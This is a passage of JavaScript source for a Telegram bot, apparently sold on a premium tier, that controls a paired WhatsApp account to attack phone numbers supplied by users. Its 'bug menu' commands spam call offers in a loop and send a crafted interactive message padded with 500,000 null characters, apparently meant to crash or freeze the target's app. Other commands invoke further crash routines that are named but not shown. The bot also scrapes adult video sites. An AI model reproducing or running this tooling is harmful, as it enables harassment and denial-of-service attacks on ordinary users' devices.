require('./settings/settings');
const { Telegraf, Markup } = require("telegraf");
const fs = require('fs');
const readline = require('readline');
const path = require("path");

const JsConfuser = require('js-confuser');
const { default: baileys, downloadContentFromMessage, proto, generateWAMessage, getContentType, prepareWAMessageMedia 
} = require("@whiskeysockets/baileys");
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { 
GroupSettingChange, 
WAGroupMetadata, 
emitGroupParticipantsUpdate, 
emitGroupUpdate, 
WAGroupInviteMessageGroupMetadata, 
GroupMetadata, 
Headers,
WA_DEFAULT_EPHEMERAL,
getAggregateVotesInPollMessage, 
generateWAMessageContent, 
areJidsSameUser, 
useMultiFileAuthState, 
fetchLatestBaileysVersion,
makeCacheableSignalKeyStore, 
makeWASocket,
makeInMemoryStore,
MediaType,
WAMessageStatus,
downloadAndSaveMediaMessage,
AuthenticationState,
initInMemoryKeyStore,
MiscMessageGenerationOptions,
useSingleFileAuthState,
BufferJSON,
WAMessageProto,
MessageOptions,
WAFlag,
WANode,
WAMetric,
ChatModification,
MessageTypeProto,
WALocationMessage,
ReconnectMode,
WAContextInfo,
ProxyAgent,
waChatKey,
MimetypeMap,
MediaPathMap,
WAContactMessage,
WAContactsArrayMessage,
WATextMessage,
WAMessageContent,
WAMessage,
BaileysError,
WA_MESSAGE_STATUS_TYPE,
MediaConnInfo,
URL_REGEX,
WAUrlInfo,
WAMediaUpload,
mentionedJid,
processTime,
Browser,
MessageType,
Presence,
WA_MESSAGE_STUB_TYPES,
Mimetype,
relayWAMessage,
Browsers,
DisconnectReason,
WASocket,
getStream,
WAProto,
isBaileys,
AnyMessageContent,
templateMessage,
InteractiveMessage,
Header
} = require("@whiskeysockets/baileys");
const axios = require('axios');
const pino = require('pino');
const chalk = require('chalk');
const { BOT_TOKEN, OWNER_ID, allowedGroupIds } = require("./config");
		const { 
	tiktokSearchVideo, 
	tiktokDownloaderVideo 
} = require('./scrape/tiktok');
	const { 
xvideosSearch,
	xvideosdl,
	xnxxdl,
	xnxxSearch
} = require('./scrape/xvid.js');
function getGreeting() {
  const hours = new Date().getHours();
  if (hours >= 0 && hours < 12) {
    return "Selamat Pagi.. 🌆";
  } else if (hours >= 12 && hours < 18) {
    return "Selamat Sore..🌇";
  } else {
    return "Selamat Malam..🌌";
  }
}
const greeting = getGreeting();

const bot = new Telegraf(BOT_TOKEN);

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));


bot.use((ctx, next) => {
  if (ctx.message && ctx.message.text) {
    const message = ctx.message;
    const senderName = message.from.first_name || message.from.username || "Unknown";
    const senderId = message.from.id;
    const chatId = message.chat.id;
    const isGroup = message.chat.type === "group" || message.chat.type === "supergroup";
    const groupName = isGroup ? message.chat.title : null;
    const messageText = message.text;
    const date = new Date(message.date * 1000).toLocaleString(); // Convert timestamp ke format waktu lokal

    console.log("\x1b[30m--------------------\x1b[0m");
    console.log(chalk.bgHex("#e74c3c").bold("▢ New Message"));
    console.log(
      chalk.bgHex("#00FF00").black(
        `   ╭─ > Tanggal: ${date} \n` +
        `   ├─ > Pesan: ${messageText} \n` +
        `   ├─ > Pengirim: ${senderName} \n` +
        `   ╰─ > Sender ID: ${senderId}`
      )
    );

    if (isGroup) {
      console.log(
        chalk.bgHex("#00FF00").black(
          `   ╭─ > Grup: ${groupName} \n` +
          `   ╰─ > GroupJid: ${chatId}`
        )
      );
    }

    console.log();
  }
  return next(); 
});

async function getBuffer(url) {

    try {

        const res = await axios.get(url, { responseType: "arraybuffer" });

        return res.data;

    } catch (error) {

        console.error(error);

        throw new Error("Gagal mengambil data.");

    }

}

const USERS_FILE = "./users.json";

let users = [];
if (fs.existsSync(USERS_FILE)) {
  try {
    const data = fs.readFileSync(USERS_FILE, "utf8");
    users = JSON.parse(data);
  } catch (error) {
    console.error("Gagal memuat daftar pengguna:", error.message);
  }
}

function saveUsersToFile() {
  try {
    fs.writeFileSync(USERS_FILE, JSON.stringify(users, null, 2), "utf8");
  } catch (error) {
    console.error("Gagal menyimpan daftar pengguna:", error.message);
  }
}
let cay = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
const usePairingCode = true;


const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({
        input: process.stdin,
        output: process.stdout
    });
    rl.question(query, (answer) => {
        rl.close();
        resolve(answer);
    });
});

const startSesi = async (phoneNumber = null) => {
    const store = makeInMemoryStore({ logger: pino().child({ level: 'silent', stream: 'store' }) });
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: !usePairingCode,
        logger: pino({ level: "silent" }),
        auth: state,
        browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({
            conversation: 'おさらぎです',
        }),
    };

    cay = makeWASocket(connectionOptions);

    if (usePairingCode && !cay.authState.creds.registered) {
        if (!phoneNumber) {
            phoneNumber = await question(chalk.black(chalk.bgCyan(`\n (!) Silahkan Masukan Nomor Kalian :\n`)));
            phoneNumber = phoneNumber.replace(/[^0-9]/g, '');
        }
       let customCode = "CAYWZZXS"
        const code = await cay.requestPairingCode(phoneNumber.trim(), customCode );
        const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;
        console.log(chalk.black(chalk.bgCyan(`Pairing Code: `)), chalk.black(chalk.bgWhite(formattedCode)));
    }

    cay.ev.on('creds.update', saveCreds);
    store.bind(cay.ev);

    cay.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'open') {
            isWhatsAppConnected = true;
            console.log(chalk.green(`
 WhatsApp berhasil terhubung! [ Succes ]
            `));
        }

        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(
                chalk.red('Koneksi WhatsApp terputus.'),
                shouldReconnect ? 'Mencoba untuk menghubungkan ulang...' : 'Silakan login ulang.'
            );
            if (shouldReconnect) {
                startSesi(phoneNumber); // Mencoba untuk menghubungkan ulang
            }
            isWhatsAppConnected = false;
        }
    });
};
startSesi();

bot.command("status", async (ctx) => {
    const connectedCount = 1; 
    const connectedDevicesList = [linkedWhatsAppNumber]; 

    const deviceList = connectedDevicesList.map((device, index) => `${index + 1}. ${device}`).join("\n");
    
    if (!isWhatsAppConnected) {
        return ctx.reply(`
╭──(  🌠 STATUS BOT   )
│ Info : 0/1
│ Perangkat : Undefined ( Kosong )
│
╰━━━ㅡ━━━━━ㅡ━━━━━━⬣
`);
    }


    ctx.reply(`
    
╭──(  🌠 STATUS BOT   )
│ Info : ${connectedCount}/1
│ Perangkat : ${deviceList}
│
╰━━━ㅡ━━━━━ㅡ━━━━━━⬣
`);
});


const photoUrls = [
  "https://files.catbox.moe/buepqo.jpg",
  "https://files.catbox.moe/viefzb.jpg",
  "https://files.catbox.moe/i83j6r.jpg",
  "https://files.catbox.moe/2monto.jpg",
];

function getRandomPhoto() {
  const randomIndex = Math.floor(Math.random() * photoUrls.length);
  return photoUrls[randomIndex];
}

async function sendMainMenu(ctx) {
  const userId = ctx.from.id;
      const senderName = ctx.message.from.first_name || ctx.message.from.username || "Pengguna"; 
const randomPhoto = getRandomPhoto();
const buttons = Markup.inlineKeyboard([
  
  [
    Markup.button.callback('𝘉𝘶𝘨𝘮𝘦𝘯𝘶 ❁', 'option1'),   
    Markup.button.callback('𝘖𝘸𝘯𝘦𝘳𝘮𝘦𝘯𝘶 ❁', 'option2'),
    Markup.button.callback('𝘙𝘢𝘯𝘥𝘰𝘮𝘮𝘦𝘯𝘶 ❁', 'option3'),
  ],
  
  [Markup.button.url('♦️', 'https://t.me/caywzzaja')],
]);
  await ctx.replyWithPhoto(getRandomPhoto(), {
    caption: `\`\`\`
— Ola' ${senderName}..
━━━━━━━━━━━━━━━━━━━━━
▢ 𝘋𝘦𝘷𝘦𝘭𝘰𝘱𝘦𝘳 : @caywzz
▢ 𝘝𝘦𝘳𝘴𝘪𝘰𝘯 : 3.2
▢ 𝘓𝘪𝘣𝘢𝘳𝘺 : Telegraf

Please Select The Button Below.

© Starevxz —  🦠
    \`\`\``,
    parse_mode: 'Markdown',
    reply_markup: buttons.reply_markup,
  });
}

bot.start(async (ctx) => {
  await sendMainMenu(ctx);
});
async function editMenu(ctx, caption, buttons) {
  try {
    await ctx.editMessageMedia(
      {
        type: 'photo',
        media: getRandomPhoto(),
        caption,
        parse_mode: 'Markdown',
      },
      {
        reply_markup: buttons.reply_markup,
      }
    );
  } catch (error) {
    console.error('Error editing menu:', error);
    await ctx.reply('Maaf, terjadi kesalahan saat mengedit pesan.');
  }
}


bot.action('startmenu', async (ctx) => {
 const userId = ctx.from.id;
  const username = ctx.from.username ? `@${ctx.from.username}` : "User tidak memiliki username";

const randomPhoto = getRandomPhoto();
    
const buttons = Markup.inlineKeyboard([
  
  [
    Markup.button.callback('𝘉𝘶𝘨𝘮𝘦𝘯𝘶 ❁', 'option1'),   
    Markup.button.callback('𝘖𝘸𝘯𝘦𝘳𝘮𝘦𝘯𝘶 ❁', 'option2'),
    Markup.button.callback('𝘙𝘢𝘯𝘥𝘰𝘮𝘮𝘦𝘯𝘶 ❁', 'option3'),
  ],
  
  [Markup.button.url('♦️', 'https://t.me/caywzzaja')],
]);
  const caption = `
\`\`\`
— Ola' ${username}..
━━━━━━━━━━━━━━━━━━━━━
▢ 𝘋𝘦𝘷𝘦𝘭𝘰𝘱𝘦𝘳 : @caywzz
▢ 𝘝𝘦𝘳𝘴𝘪𝘰𝘯 : 3.2
▢ 𝘓𝘪𝘣𝘢𝘳𝘺 : Telegraf

Please Select The Button Below.

© Starevxz —  🦠
    \`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});
bot.action('option1', async (ctx) => {
 const userId = ctx.from.id;
  
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('𝘉𝘢𝘤𝘬 𝘛𝘰 𝘔𝘦𝘯𝘶 ❁', 'startmenu')],
  ]);

  const caption = `
\`\`\`
— B U G M E N U
🍁
▢ /xfloodgc ( bug group )
︺
▢ /spamcall
︺
▢ /delay-invis ( Top )
»
▢ /xcios
━━━━━━━━━━━━━━━━━━━━━
    \`\`\`
`;

  await editMenu(ctx, caption, buttons);
});

bot.action('option2', async (ctx) => {
 
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('𝘉𝘢𝘤𝘬 𝘛𝘰 𝘔𝘦𝘯𝘶 ❁', 'startmenu')],
  ]);

  const caption = `
  \`\`\`
— O W N E R M E N U ⌯
»
▢ /addprem
︺
▢ /delprem
︺
▢ /addowner
︺
▢ /delowner
︺
▢ /addadmin
︺
▢ /deladmin
︺
▢ /cdmurbug < true/ false >
»
━━━━━━━━━━━━━━━━━━━━━
\`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});
bot.action('option3', async (ctx) => {
 
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('𝘉𝘢𝘤𝘬 𝘛𝘰 𝘔𝘦𝘯𝘶 ❁', 'startmenu')],
  ]);

  const caption = `
  \`\`\`
— R A N D O M M E N U ☄

﹝▢ /hentaivid
﹝▢ /rule34 < query >
﹝▢ /hentaisearch < query >
﹝▢ /spotifysearch < query >
﹝▢ /tiktoksearch < query >
﹝▢ /play < query >
﹝▢ /xvid < query >
﹝▢ /tiktokmp3 < url >
﹝▢ /tiktokmp4 < url >
﹝▢ /ytmp3 < url >
﹝▢ /ytmp4 < url >
﹝▢ /spotifydownload
﹝▢ /xvid < url >
﹝▢ /welcome < True / False >
﹝▢ /brat < text >
﹝▢ /bratgif < text >
»
━━━━━━━━━━━━━━━━━━━━━
  \`\`\`
  `;

  await editMenu(ctx, caption, buttons);
});

const o = fs.readFileSync(`./o.jpg`)

const USERS_PREMIUM_FILE = 'usersPremium.json';

let usersPremium = {};
if (fs.existsSync(USERS_PREMIUM_FILE)) {
    usersPremium = JSON.parse(fs.readFileSync(USERS_PREMIUM_FILE, 'utf8'));
} else {
    fs.writeFileSync(USERS_PREMIUM_FILE, JSON.stringify({}));
}

function isPremium(userId) {
    return usersPremium[userId] && usersPremium[userId].premiumUntil > Date.now();
}

function addPremium(userId, duration) {
    const expireTime = Date.now() + duration * 24 * 60 * 60 * 1000; // Durasi dalam hari
    usersPremium[userId] = { premiumUntil: expireTime };
    fs.writeFileSync(USERS_PREMIUM_FILE, JSON.stringify(usersPremium, null, 2));
}
bot.command('statusprem', (ctx) => {
    const userId = ctx.from.id;

    if (isPremium(userId)) {
        const expireDate = new Date(usersPremium[userId].premiumUntil);
        return ctx.reply(`✅ You have premium access.\n🗓 Expiration: ${expireDate.toLocaleString()}`);
    } else {
        return ctx.reply('❌ You do not have premium access.');
    }
});
  bot.command('listprem', async (ctx) => {
    const premiumUsers = Object.entries(usersPremium)
        .filter(([userId, data]) => data.premiumUntil > Date.now())
        .map(([userId, data]) => {
            const expireDate = new Date(data.premiumUntil).toLocaleString();
            return {
                userId,
                expireDate
            };
        });

    if (premiumUsers.length > 0) {
        const userDetails = await Promise.all(
            premiumUsers.map(async ({ userId, expireDate }) => {
                try {
                    const user = await ctx.telegram.getChat(userId);
                    const username = user.username || user.first_name || 'Unknown';
                    return `- User ID: ${userId}\n  📝 Username: @${username}\n  🗓 Expiration: ${expireDate}`;
                } catch (error) {
                    console.error(`Error fetching user ${userId}:`, error);
                    return `- User ID: ${userId}\n  📝 Username: Unknown\n  🗓 Expiration: ${expireDate}`;
                }
            })
        );

        const caption = `📋 𝙇𝙞𝙨𝙩 𝙋𝙧𝙚𝙢𝙞𝙪𝙢 \n\n${userDetails.join('\n\n')}`;
        const photoUrl = 'https://files.catbox.moe/mzr41r.jpg'; // Ganti dengan URL gambar

        const keyboard = [
            [
                {
                    text: "ぢ",
                    callback_data: "/menu"
                },
                {
                    text: "☁️ Support Owner",
                    url: "https://t.me/caywzzaja"
                }
            ]
        ];

        return ctx.replyWithPhoto(getRandomPhoto(), {
            caption: caption,
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } else {
        return ctx.reply('❌ No users currently have premium access.');
    }
});  
bot.command('addprem', (ctx) => {
    const ownerId = ctx.from.id.toString();
    const userId = ctx.from.id;


    if (ownerId !== OWNER_ID && !isCaywzzaja(userId)) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 3) {
        return ctx.reply('❌ Usage: /addpremium <user_id> <duration_in_days>');
    }

    const targetUserId = args[1];
    const duration = parseInt(args[2]);

    if (isNaN(duration)) {
        return ctx.reply('❌ Invalid duration. It must be a number (in days).');
    }

    addPremium(targetUserId, duration);
    ctx.reply(`✅ User ${targetUserId} has been granted premium access for ${duration} days.`);
});
bot.command('delprem', (ctx) => {
    const ownerId = ctx.from.id.toString();
    if (ownerId !== OWNER_ID) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: /deleteprem <user_id>');
    }

    const targetUserId = args[1];

    const wasDeleted = removePremium(targetUserId);

    if (wasDeleted) {
        ctx.reply(`✅ User ${targetUserId} premium access has been removed.`);
    } else {
        ctx.reply(`❌ Failed to remove premium access for user ${targetUserId}.`);
    }
}); 
bot.command("restart", async (ctx) => {
  if (ctx.from.id !== Dev_ID) {
    return ctx.reply("❌ Hanya Developer yang boleh menggunakan fitur ini!");
  }

  try {
    await ctx.reply("🔄 Bot akan restart dalam beberapa detik...");
    setTimeout(() => {
      process.exit(0); 
    }, 3000);
  } catch {
    ctx.reply("❌ Terjadi kesalahan saat mencoba restart bot.");
  }
});
function removePremium(userId) {
    console.log(`Removing premium access for user: ${userId}`);
    return true; 
}
bot.command('premiumfeature', (ctx) => {
    const userId = ctx.from.id;

      if (!isPremium(userId)) {
        return ctx.reply('❌ This feature is for premium users only. Upgrade to premium to use this command.');
    }

    ctx.reply('🎉 Welcome to the premium-only feature! Enjoy exclusive benefits.');
});
const USERS_CAYWZZAJA_FILE = 'usersCaywzzaja.json';
let usersCaywzzaja = {};
if (fs.existsSync(USERS_CAYWZZAJA_FILE)) {
    usersCaywzzaja = JSON.parse(fs.readFileSync(USERS_CAYWZZAJA_FILE, 'utf8'));
} else {
    fs.writeFileSync(USERS_CAYWZZAJA_FILE, JSON.stringify({}));
}

function isCaywzzaja(userId) {
    return usersCaywzzaja[userId] && usersCaywzzaja[userId].caywzzajaUntil > Date.now();
}

function addCaywzzaja(userId, duration) {
    const expireTime = Date.now() + duration * 24 * 60 * 60 * 1000; // Durasi dalam hari
    usersCaywzzaja[userId] = { caywzzajaUntil: expireTime };
    fs.writeFileSync(USERS_CAYWZZAJA_FILE, JSON.stringify(usersCaywzzaja, null, 2));
}

bot.command('statusowner', (ctx) => {
    const userId = ctx.from.id;

    if (isCaywzzaja(userId)) {
        const expireDate = new Date(usersCaywzzaja[userId].caywzzajaUntil);
        return ctx.reply(`✅ You have Owner access.\n🗓 Expiration: ${expireDate.toLocaleString()}`);
    } else {
        return ctx.reply('❌ You do not have Owner Acess.');
    }
});
bot.command('listowner', async (ctx) => {
    const caywzzajaUsers = Object.entries(usersCaywzzaja)
        .filter(([userId, data]) => data.caywzzajaUntil > Date.now())
        .map(([userId, data]) => {
            const expireDate = new Date(data.caywzzajaUntil).toLocaleString();
            return {
                userId,
                expireDate
            };
        });

    if (caywzzajaUsers.length > 0) {
        const userDetails = await Promise.all(
            caywzzajaUsers.map(async ({ userId, expireDate }) => {
                try {
                    const user = await ctx.telegram.getChat(userId);
                    const username = user.username || user.first_name || 'Unknown';
                    return `- User ID: ${userId}\n  📝 Username: @${username}\n  🗓 Expiration: ${expireDate}`;
                } catch (error) {
                    console.error(`Error fetching user ${userId}:`, error);
                    return `- User ID: ${userId}\n  📝 Username: Unknown\n  🗓 Expiration: ${expireDate}`;
                }
            })
        );

        const caption = `📋 𝙇𝙞𝙨𝙩 𝙊𝙬𝙣𝙚𝙧𝙨 \n\n${userDetails.join('\n\n')}`;
        const photoUrl = 'https://files.catbox.moe/mzr41r.jpg'; 

        const keyboard = [
            [
                {
                    text: "ぢ",
                    callback_data: "/menu"
                },
                {
                    text: "☁️ Support Owner",
                    url: "https://t.me/caywzzaja"
                }
            ]
        ];

        return ctx.replyWithPhoto(getRandomPhoto(), {
            caption: caption,
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } else {
        return ctx.reply('❌ No users currently have Owner access.');
    }
});

bot.command('addowner', (ctx) => {
    const userId = ctx.from.id.toString();


    if (userId !== OWNER_ID && !isAdmin(userId)) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 3) {
        return ctx.reply('❌ Usage: /addowner <user_id> <duration_in_days>');
    }

    const targetUserId = args[1];
    const duration = parseInt(args[2]);

    if (isNaN(duration)) {
        return ctx.reply('❌ Invalid duration. It must be a number (in days).');
    }

    addCaywzzaja(targetUserId, duration);
    ctx.reply(`✅ User ${targetUserId} has been granted owner access for ${duration} days.`);
});

bot.command('delowner', (ctx) => {
    const userId = ctx.from.id.toString();

    
    if (userId !== OWNER_ID && !isAdmin(userId)) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: /delowner <user_id>');
    }

    const targetUserId = args[1];

    const wasDeleted = removeCaywzzaja(targetUserId);

    if (wasDeleted) {
        ctx.reply(`✅ User ${targetUserId} owner access has been removed.`);
    } else {
        ctx.reply(`❌ Failed to remove owner access for user ${targetUserId}.`);
    }
});
function removeCaywzzaja(userId) {
    console.log(`Removing caywzzaja access for user: ${userId}`);
    return true; 
}

const blacklistedUsers = [7541101209, 7104476614, 7403848180];

bot.use((ctx, next) => {
  if (ctx.from && blacklistedUsers.includes(ctx.from.id)) {
    return ctx.reply('Lu Ngapain?');
  }
  return next();
});

bot.command('caywzzajafeature', (ctx) => {
    const userId = ctx.from.id;

    if (!isCaywzzaja(userId)) {
        return ctx.reply('❌ This feature is for caywzzaja users only. Upgrade to caywzzaja to use this command.');
    }

    ctx.reply('🎉 Welcome to the caywzzaja-only feature! Enjoy exclusive benefits.');
});
const ADMINS_FILE = 'admins.json';
let admins = {};
if (fs.existsSync(ADMINS_FILE)) {
    admins = JSON.parse(fs.readFileSync(ADMINS_FILE, 'utf8'));
} else {
    fs.writeFileSync(ADMINS_FILE, JSON.stringify({}));
}

function isAdmin(userId) {
    return admins[userId];
}

function addAdmin(userId) {
    admins[userId] = true;
    fs.writeFileSync(ADMINS_FILE, JSON.stringify(admins, null, 2));
}

function removeAdmin(userId) {
    if (admins[userId]) {
        delete admins[userId];
        fs.writeFileSync(ADMINS_FILE, JSON.stringify(admins, null, 2));
        return true;
    }
    return false;
}

bot.command('addadmin', (ctx) => {
    const ownerId = ctx.from.id.toString();

    if (ownerId !== OWNER_ID) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: /addadmin <user_id>');
    }

    const targetUserId = args[1];

    if (isAdmin(targetUserId)) {
        return ctx.reply(`✅ User ${targetUserId} is already an admin.`);
    }

    addAdmin(targetUserId);
    ctx.reply(`✅ User ${targetUserId} has been added as an admin.`);
});

bot.command('deladmin', (ctx) => {
    const ownerId = ctx.from.id.toString();

    if (ownerId !== OWNER_ID) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }

    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: /deladmin <user_id>');
    }

    const targetUserId = args[1];

    if (!isAdmin(targetUserId)) {
        return ctx.reply(`❌ User ${targetUserId} is not an admin.`);
    }

    const wasRemoved = removeAdmin(targetUserId);
    if (wasRemoved) {
        ctx.reply(`✅ User ${targetUserId} has been removed from admins.`);
    } else {
        ctx.reply(`❌ Failed to remove admin ${targetUserId}.`);
    }
}); 
bot.command('listadmin', (ctx) => {
    const adminList = Object.keys(admins);

    if (adminList.length > 0) {
        const details = adminList.map((userId) => `- User ID: ${userId}`).join('\n');
        ctx.reply(`📋 𝙇𝙞𝙨𝙩 𝘼𝙙𝙢𝙞𝙣𝙨\n\n${details}`);
    } else {
        ctx.reply('❌ No admins found.');
    }
});
bot.command('adminfeature', (ctx) => {
    const userId = ctx.from.id;

    if (!isAdmin(userId)) {
        return ctx.reply('❌ This feature is for admins only. Contact the owner for access.');
    }

    ctx.reply('🎉 Welcome to the admin-only feature! Enjoy exclusive benefits.');
});

const cooldowns2 = new Map();

const COOLDOWN_DURATION = 120000;

let isCooldownActive = true;


const cooldownMiddleware = (ctx, next) => {
  const userId = ctx.from.id.toString(); 

 
  if (userId === OWNER_ID || isAdmin(userId)) {
    return next(); 
  }

  if (!isCooldownActive) {
   
    return next();
  }
  if (cooldowns2.has(userId)) {
    const remainingTime = ((cooldowns2.get(userId) + COOLDOWN_DURATION) - Date.now()) / 1000;
    return ctx.reply(`⏳ You must wait ${remainingTime.toFixed(1)} seconds before using this command again.`);
  }

  cooldowns2.set(userId, Date.now());
  
  setTimeout(() => cooldowns2.delete(userId), COOLDOWN_DURATION);

  return next();
};

bot.command('cdmurbug', (ctx) => {
  const args = ctx.message.text.split(' ')[1]?.toLowerCase();
     const userId = ctx.from.id;
 const ownerId = ctx.from.id.toString();

    if (ownerId !== OWNER_ID && !isCaywzzaja(userId)) {
        return ctx.reply('❌ You are not authorized to use this command.');
    }    
  if (args === 'true') {
    isCooldownActive = true;
    ctx.reply('✅ Cooldown diaktifkan.');
  } else if (args === 'false') {
    isCooldownActive = false;
    ctx.reply('❌ Cooldown dinonaktifkan.');
  } else {
    ctx.reply('⚙️ Gunakan /cdmurbug true untuk mengaktifkan atau /cdmurbug false untuk menonaktifkan.');
  }
});
const process = require('process');
const prosesrespone = (target, ctx) => {
    const videoUrl = 'https://files.catbox.moe/pg5sz1.mp4';
    const senderName = ctx.message.from.first_name || ctx.message.from.username || "Pengguna";

    const caption = `
<b>⎯⎯⎯⎯⎯⎯⎯  PROSES DIMULAI  ⎯⎯⎯⎯⎯⎯⎯</b>

•  <b>Target</b>     › <code>${target}</code>
•  <b>Peminta</b>    › <i>${senderName}</i>
•  <b>Status</b>     › Proses ( ! )

<tg-spoiler>ちょっと待ってください.</tg-spoiler>

<b>⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯</b>
`;

    const keyboard = [
        [
            { text: "🌸", url: "https://t.me/caywzzaja" }
        ]
    ];

    ctx.replyWithVideo({ url: videoUrl }, {
        caption: caption,
        parse_mode: "HTML",
        reply_markup: {
            inline_keyboard: keyboard
        }
    }).then(() => {
        console.log(chalk.green.bold('(!) Procces Sending.'));
    }).catch((error) => {
        console.error('Error sending process response:', error);
    });
};
const donerespone = (target, ctx) => {
    const videoUrl = 'https://files.catbox.moe/pg5sz1.mp4';
    const senderName = ctx.message.from.first_name || ctx.message.from.username || "Pengguna";

    const caption = `
<b>⎯⎯⎯⎯⎯⎯⎯  PROSES SELESAI  ⎯⎯⎯⎯⎯⎯⎯</b>

•  <b>Target</b>     › <code>${target}</code>
•  <b>Peminta</b>    › <i>${senderName}</i>
•  <b>Status</b>     › Succes ( ! )

<tg-spoiler>成功する！</tg-spoiler>

<b>⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯</b>
`;

    const keyboard = [
        [
            { text: "🌿", url: "https://t.me/caywzzaja" }
        ]
    ];

    ctx.replyWithVideo({ url: videoUrl }, {
        caption: caption,
        parse_mode: "HTML",
        reply_markup: {
            inline_keyboard: keyboard
        }
    }).then(() => {
        console.log(chalk.green.bold('(!) Done Sending!')); 
    }).catch((error) => {
        console.error('Error sending done response:', error);
    });
};

const kirimpesan = async (number, message) => {
  try {
    const target = `${number}@s.whatsapp.net`;
    await cay.sendMessage(target, {
      text: message
    });
    console.log(`Pesan dikirim ke ${number}: ${message}`);
  } catch (error) {
    console.error(`Gagal mengirim pesan ke WhatsApp (${number}):`, error.message);
  }
};
const checkWhatsAppConnection = (ctx, next) => {
  if (!isWhatsAppConnected) {
    ctx.reply(`
╭──(  ❌ ERROR   )
│
│ Device Belom Terhubung
│ Tolong Sambungin Terlebih Dahulu😡
│
╰━━━ㅡ━━━━━ㅡ━━━━━━⬣
`);
    return;
  }
  next();
};
const QBug = {
  key: {
    remoteJid: "p",
    fromMe: false,
    participant: "0@s.whatsapp.net"
  },
  message: {
    interactiveResponseMessage: {
      body: {
        text: "Sent",
        format: "DEFAULT"
      },
      nativeFlowResponseMessage: {
        name: "galaxy_message",
        paramsJson: `{\"screen_2_OptIn_0\":true,\"screen_2_OptIn_1\":true,\"screen_1_Dropdown_0\":\"TrashDex Superior\",\"screen_1_DatePicker_1\":\"1028995200000\",\"screen_1_TextInput_2\":\"devorsixcore@trash.lol\",\"screen_1_TextInput_3\":\"94643116\",\"screen_0_TextInput_0\":\"radio - buttons${"\0".repeat(500000)}\",\"screen_0_TextInput_1\":\"Anjay\",\"screen_0_Dropdown_2\":\"001-Grimgar\",\"screen_0_RadioButtonsGroup_3\":\"0_true\",\"flow_token\":\"AQAAAAACS5FpgQ_cAAAAAE0QI3s.\"}`,
        version: 3
      }
    }
  }
};
bot.command("spamcall", cooldownMiddleware, checkWhatsAppConnection, async ctx => {
  const q = ctx.message.text.split(" ")[1]; 
    const userId = ctx.from.id;


    if (!isPremium(userId)) {
        return ctx.reply('❌ This feature is for premium users only. Upgrade to premium to use this command.');
    }
  if (!q) {
    return ctx.reply(`Example: commandnya 62×××`);
  }

  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await prosesrespone(target, ctx);

  
  for (let i = 0; i < 40; i++) {
          await sendOfferCall(target);
  }

  
  await donerespone(target, ctx);
});


bot.command("delay-invis", cooldownMiddleware, checkWhatsAppConnection, async ctx => {
  const q = ctx.message.text.split(" ")[1]; 
    const userId = ctx.from.id;


    if (!isPremium(userId)) {
        return ctx.reply('❌ This feature is for premium users only. Upgrade to premium to use this command.');
    }
  if (!q) {
    return ctx.reply(`Example: commandnya 62×××`);
  }

  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await prosesrespone(target, ctx);
  
await sleep(5000);
    await donerespone(target, ctx);
    
    await delaymakeroverload1(target);
  

  

});
bot.command("xcandro", cooldownMiddleware, checkWhatsAppConnection, async ctx => {
  const q = ctx.message.text.split(" ")[1]; 
    const userId = ctx.from.id;

      

    if (!isPremium(userId)) {
        return ctx.reply('❌ This feature is for premium users only. Upgrade to premium to use this command.');
    }
  if (!q) {
    return ctx.reply(`Example: commandnya 62×××`);
  }

  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await prosesrespone(target, ctx);
await sleep(5000);
    await donerespone(target, ctx);
           await MatrixOverLoad1(target);
  
});

bot.command("xcios", cooldownMiddleware, checkWhatsAppConnection, async ctx => {
  const q = ctx.message.text.split(" ")[1]; 
    const userId = ctx.from.id;


    if (!isPremium(userId)) {
        return ctx.reply('❌ This feature is for premium users only. Upgrade to premium to use this command.');
    }
  if (!q) {
    return ctx.reply(`Example: commandnya 62×××`);
  }

  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await prosesrespone(target, ctx);

  
  for (let i = 0; i < 5; i++) {
           await BugIos(target);
  }

  
  await donerespone(target, ctx);

  return ctx.reply('Proses selesai.');
});


bot.command("spotifydownload", async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1);
  if (!args.length) {
    return ctx.reply("❌ Harap masukkan link Spotify!\n\nFormat: `/spotify <url>`", { parse_mode: "Markdown" });
  }

  const url = args[0];
  const apiUrl = `https://api.vreden.my.id/api/spotify?url=${encodeURIComponent(url)}`;

  try {
